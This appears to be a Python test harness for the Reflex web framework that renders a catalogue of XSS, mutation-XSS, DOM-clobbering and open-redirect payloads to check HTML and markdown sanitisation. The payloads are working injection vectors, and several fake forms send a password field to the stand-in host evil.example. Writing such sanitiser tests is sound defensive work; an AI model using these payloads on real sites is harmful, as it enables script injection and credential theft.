import reflex as rx

def P(i): return f"window.__pwn=(window.__pwn||[]).concat('{i}')"

HTML = {
 "img": f"<img src=x onerror=\"{P('img')}\">",
 "script": f"<script>{P('script')}</script>",
 "svg": f"<svg><script>{P('svg')}</script><a xlink:href=\"javascript:{P('svga')}\"><text y=20>svglink</text></a></svg>",
 "ajs": f"<a id=ajs href=\"javascript:{P('ajs')}\">x</a>",
 "ajs2": f"<a id=ajs2 href=\"&#x6a;ava\tscript:{P('ajs2')}\">x</a>",
 "adata": "<a id=adata href=\"data:text/html,<script>alert(1)</script>\">x</a>",
 "target": "<a href='https://example.com' target='_blank' rel='noopener'>ext</a>",
 "iframe": "<iframe src='https://www.youtube.com/embed/x' srcdoc='<script>1</script>'></iframe>",
 "form": "<form action='https://evil.example/steal' method='post'><input name='password' type='password' placeholder='Re-enter password'><button formaction='https://evil.example/2'>Go</button></form>",
 "style_attr": "<p style='color:red'>red</p><table style='width:100%' class='dataframe' border='1'><tr><td style='text-align:right'>1</td></tr></table>",
 "style_tag": "<style>.x{color:red}</style><p class='x'>styled</p>",
 "class_overlay": "<div class='rt-BaseDialogOverlay rt-DialogOverlay fixed inset-0' id='root'>overlay</div>",
 "clobber": "<img name='cookie' src='x.png'><form id='getBackendURL'></form><a id='__reflex'></a>",
 "meta": "<meta http-equiv='refresh' content='0;url=https://evil.example'><base href='https://evil.example/'><link rel='stylesheet' href='https://evil.example/x.css'>",
 "details": f"<details open ontoggle=\"{P('details')}\"><summary>s</summary>d</details>",
 "video": "<video controls src='https://example.com/a.mp4'></video><audio controls src='a.mp3'></audio>",
 "svgstyle": "<svg width='20' height='20'><rect width='20' height='20' style='fill:red' fill='blue'/><use href='#x'/></svg>",
 "math": f"<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror={P('mxss')}&gt;\">",
 "noscript": f"<noscript><p title=\"</noscript><img src=x onerror={P('noscript')}>\">",
 "imgext": "<img src='https://evil.example/track.gif?c=1'>",
 "data_attr": "<div data-foo='1' aria-label='z' role='button' tabindex='0'>d</div>",
 "template": f"<template><img src=x onerror=\"{P('tpl')}\"></template>",
 "pandas": "<table border=\"1\" class=\"dataframe\"><thead><tr style=\"text-align: right;\"><th></th><th>a</th></tr></thead><tbody><tr><th>0</th><td>1</td></tr></tbody></table>",
 "plotly": "<div id='plt'></div><script src='https://cdn.plot.ly/plotly-latest.min.js'></script>",
}
MD = {
 "link_js": f"[x](javascript:{P('mdlink')})",
 "autolink_js": f"<javascript:{P('auto')}>",
 "img_js": f"![x](javascript:{P('mdimg')})",
 "raw_a_js": f"<a href=\"javascript:{P('rawa')}\">rawa</a>",
 "raw_img": f"<img src=x onerror=\"{P('mdrawimg')}\">",
 "iframe": f"<iframe srcdoc=\"<script>parent.{P('mdiframe')}</script>\"></iframe>",
 "script": f"<script>{P('mdscript')}</script>",
 "svg": f"<svg onload=\"{P('mdsvg')}\"><script>{P('mdsvg2')}</script></svg>",
 "details": f"<details open ontoggle=\"{P('mddetails')}\"><summary>sum</summary>body</details>",
 "form": "<form action='https://evil.example/steal'><input name='password' type='password'><button>Go</button></form>",
 "style": "<span style='color:red'>red</span> <div class='text-red-500' align='center'>cls</div> <font color='red'>f</font> <u>u</u> <mark>m</mark> <kbd>k</kbd> <sub>s</sub> <center>c</center>",
 "media": "<video controls src='https://example.com/a.mp4'></video> <img src='https://example.com/a.png' width='10' height='10' alt='a'> <img src='data:image/png;base64,iVBORw0KGgo='>",
 "math_inline": "inline $a^2$ and $\\href{javascript:alert(1)}{click}$",
 "math_block": "$$\n\\int_0^1 x dx\n$$",
 "raw_math": f"<code class=\"math-inline\">\\href{{javascript:{P('katex')}}}{{k}} \\htmlData{{x=y}}{{z}}</code>",
 "code": "```python\nprint('hi')\n```\n\ninline `code`",
 "table": "| a | b |\n|:--|--:|\n| 1 | 2 |",
 "task": "- [x] done\n- [ ] todo",
 "footnote": "text[^1]\n\n[^1]: note",
 "heading_id": "<h2 id='root'>h</h2><a name='cookie' id='x'>n</a>",
 "data_link": "[d](data:text/html,<script>alert(1)</script>) <a href='data:text/html,x'>rd</a>",
 "target": "<a href='https://example.com' target='_blank'>t</a>",
 "nested_md": "<div>\n\n**bold in div**\n\n</div>",
 "comment": "<!-- c --> after",
 "mapped_iframe": "<custom-x onclick='1'>cx</custom-x>",
}

class S(rx.State):
    html: dict[str, str] = {}
    md: dict[str, str] = {}
    one: str = ""
    url: str = ""
    @rx.event
    def load(self):
        self.html = HTML
        self.md = MD
        self.one = HTML["img"].replace("'img'", "'dyn'")
    @rx.event
    def set_url(self, v: str): self.url = v
    @rx.event
    def go(self): return rx.redirect(self.url)
    @rx.event
    def go_ext(self): return rx.redirect(self.url, is_external=True)
    @rx.event
    def dl(self): return rx.download(url=self.url, filename="f.txt")
    @rx.event
    def bup(self): return rx.download(url=rx.get_upload_url(self.url))
    @rx.var
    def dyn_html(self) -> rx.Component:
        return rx.html(self.one.replace("dyn", "dynhtml"))
    @rx.var
    def dyn_md(self) -> rx.Component:
        return rx.markdown(self.one.replace("dyn", "dynmd"))
    @rx.var
    def dyn_html_san(self) -> rx.Component:
        return rx.html(self.one.replace("dyn", "dynhtmlsan"), sanitize=True)
    @rx.var
    def dyn_md_san(self) -> rx.Component:
        return rx.markdown(self.one.replace("dyn", "dynmdsan"), sanitize=True)

def index():
    return rx.el.div(rx.foreach(S.html, lambda kv: rx.el.div(rx.html(kv[1]), id="h-" + kv[0])), id="done-" + S.html.length().to_string())

def md():
    return rx.el.div(rx.foreach(S.md, lambda kv: rx.el.div(rx.markdown(kv[1]), id="m-" + kv[0])), id="done-" + S.md.length().to_string())

def mdmap():
    cm = {"a": lambda text, **props: rx.el.a(text, **props),
          "img": lambda text, **props: rx.el.img(**props)}
    return rx.el.div(rx.foreach(S.md, lambda kv: rx.el.div(rx.markdown(kv[1], component_map=cm), id="m-" + kv[0])), id="done-" + S.md.length().to_string())

def dyn1(): return rx.el.div(S.dyn_html, id="d")
def dyn2(): return rx.el.div(S.dyn_md, id="d")
def dyn3(): return rx.el.div(S.dyn_html_san, id="d")
def dyn4(): return rx.el.div(S.dyn_md_san, id="d")

def nav():
    return rx.el.div(
        rx.el.input(id="u", on_change=S.set_url),
        rx.el.button("go", id="go", on_click=S.go),
        rx.el.button("ext", id="ext", on_click=S.go_ext),
        rx.el.button("dl", id="dl", on_click=S.dl),
        rx.el.button("fe", id="fe", on_click=rx.redirect(S.url)),
        rx.el.button("fdl", id="fdl", on_click=rx.download(url=S.url, filename="f.txt")),
        rx.el.button("bup", id="bup", on_click=S.bup),
        rx.el.span(S.url, id="cur"),
    )

app = rx.App()
app.add_page(index, route="/", on_load=S.load)
app.add_page(md, route="/md", on_load=S.load)
app.add_page(mdmap, route="/mdmap", on_load=S.load)
for i, f in enumerate([dyn1, dyn2, dyn3, dyn4], 1):
    app.add_page(f, route=f"/dyn{i}", on_load=S.load)
app.add_page(nav, route="/nav")
